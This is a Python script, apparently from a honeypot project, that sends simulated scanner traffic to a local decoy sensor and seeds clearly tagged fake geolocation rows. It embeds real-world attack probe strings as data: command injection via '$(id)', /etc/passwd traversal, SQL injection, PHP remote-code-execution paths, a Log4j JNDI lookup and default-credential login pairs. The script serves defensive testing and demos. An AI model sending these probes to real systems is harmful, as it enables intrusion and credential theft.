#!/usr/bin/env python3
"""Replay scanner-like traffic against YOUR OWN local sensor for demos and testing.

Every request is a harmless string sent to localhost; payloads are the kind of
probe strings already present in public scanner logs, aimed at a decoy that
cannot execute anything.

Source IPs come from the RFC 5737 documentation ranges (192.0.2.0/24,
198.51.100.0/24, 203.0.113.0/24) via X-Forwarded-For, so start the sensor with
HONEYLURE_TRUST_PROXY=true when running this, and never in production.

    HONEYLURE_TRUST_PROXY=true python -m honeylure serve &
    python tools/simulate_traffic.py --requests 600
    python tools/simulate_traffic.py --seed-geo data/honeylure.db   # after `ingest`

--seed-geo writes *made-up* geo/ASN rows for those documentation IPs, tagged
source='simulated'. The HTML report detects that and prints a "simulated data"
banner on itself, so a demo screenshot can never be mistaken for real intel.
"""

from __future__ import annotations

import argparse
import http.client
import json
import random
import sqlite3
import time

PROBES = [
    # (weight, method, path, body, content-type)
    (14, "GET", "/", None, None),
    (10, "GET", "/.env", None, None),
    (8, "GET", "/.git/config", None, None),
    (5, "GET", "/.git/HEAD", None, None),
    (6, "GET", "/wp-login.php", None, None),
    (6, "POST", "/wp-login.php", "log={u}&pwd={p}&wp-submit=Log+In", "application/x-www-form-urlencoded"),
    (6, "POST", "/admin/login", "username={u}&password={p}", "application/x-www-form-urlencoded"),
    (3, "POST", "/api/v1/auth/login", '{{"username":"{u}","password":"{p}"}}', "application/json"),
    (5, "GET", "/admin", None, None),
    (4, "GET", "/phpmyadmin/index.php", None, None),
    (4, "GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", None, None),
    (3, "GET", "/cgi-bin/luci/;stok=/locale?form=country&country=$(id)", None, None),
    (3, "GET", "/index.php?s=/index/\\think\\app/invokefunction", None, None),
    (3, "GET", "/static/..%2f..%2f..%2fetc%2fpasswd", None, None),
    (3, "GET", "/products?id=1%27%20UNION%20SELECT%201,2,3--", None, None),
    (3, "GET", "/api/v1/users", None, None),
    (3, "GET", "/actuator/env", None, None),
    (2, "GET", "/backup.sql", None, None),
    (2, "GET", "/server-status", None, None),
    (2, "GET", "/robots.txt", None, None),
    (2, "GET", "/boaform/admin/formLogin", None, None),
    (2, "POST", "/GponForm/diag_Form?images/", "XWebPageName=diag&diag_action=ping", "text/plain"),
    (2, "GET", "/?q={{7*7}}", None, None),
]
LOG4J = "${jndi:ldap://203.0.113.66:1389/Exploit}"
UAS = [
    (20, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"),
    (12, "Mozilla/5.0 zgrab/0.x"),
    (10, "python-requests/2.31.0"),
    (8, "Go-http-client/1.1"),
    (6, "curl/8.4.0"),
    (5, "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"),
    (4, "Nuclei - Open-source project (github.com/projectdiscovery/nuclei)"),
    (4, ""),
    (2, "Hello, world"),
]
CREDS = [("admin", "admin"), ("admin", "123456"), ("root", "root"), ("admin", "password"),
         ("test", "test"), ("user", "user"), ("admin", "admin123"), ("administrator", "P@ssw0rd"),
         ("support", "support"), ("guest", "guest")]
IPS = [f"{net}.{i}" for net in ("192.0.2", "198.51.100", "203.0.113") for i in range(10, 40)]
DEMO_GEO = [("United States", "US", 14061, "DigitalOcean, LLC"), ("Germany", "DE", 24940, "Hetzner Online GmbH"),
            ("China", "CN", 4134, "Chinanet"), ("Netherlands", "NL", 49981, "WorldStream B.V."),
            ("Russia", "RU", 9009, "M247 Europe SRL"), ("Brazil", "BR", 28573, "Claro NXT"),
            ("Singapore", "SG", 16509, "Amazon.com, Inc."), ("United States", "US", 396982, "Google LLC"),
            ("India", "IN", 9829, "BSNL"), ("Vietnam", "VN", 45899, "VNPT Corp")]


def pick(weighted):
    return random.choices([w[1:] if len(w) > 2 else w[1] for w in weighted],
                          weights=[w[0] for w in weighted])[0]


def run(host: str, port: int, n: int):
    heavy = random.sample(IPS, 8)              # a few noisy sources, long tail of others
    for _ in range(n):
        method, path, body, ctype = pick(PROBES)
        u, p = random.choice(CREDS)
        headers = {"X-Forwarded-For": random.choice(heavy) if random.random() < .6 else random.choice(IPS)}
        ua = pick(UAS)
        if ua:
            headers["User-Agent"] = ua
        if random.random() < 0.03:
            headers["User-Agent"] = LOG4J
        if body:
            body = body.format(u=u, p=p)
            headers["Content-Type"] = ctype
        c = http.client.HTTPConnection(host, port, timeout=10)
        try:
            c.request(method, path, body=body, headers=headers)
            c.getresponse().read()
        except OSError as exc:
            print("request failed:", exc)
        finally:
            c.close()
    print(f"sent {n} requests to {host}:{port}")


def seed_geo(db_path: str):
    conn = sqlite3.connect(db_path)
    rows = []
    for ip in IPS:
        country, cc, asn, org = DEMO_GEO[int(ip.rsplit(".", 1)[1]) * 7 % len(DEMO_GEO)]
        rows.append((ip, country, cc, None, None, None, asn, org, org, "simulated"))
    conn.executemany("INSERT OR REPLACE INTO ip_info(ip,country,country_code,city,lat,lon,asn,as_org,isp,source) "
                     "VALUES (?,?,?,?,?,?,?,?,?,?)", rows)
    conn.commit()
    print(f"seeded {len(rows)} SIMULATED geo rows into {db_path}")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--requests", type=int, default=400)
    ap.add_argument("--seed-geo", metavar="DB", help="write simulated geo rows for demo IPs, then exit")
    a = ap.parse_args()
    if a.seed_geo:
        seed_geo(a.seed_geo)
    else:
        started = time.time()
        run(a.host, a.port, a.requests)
        print(f"took {time.time() - started:.1f}s")
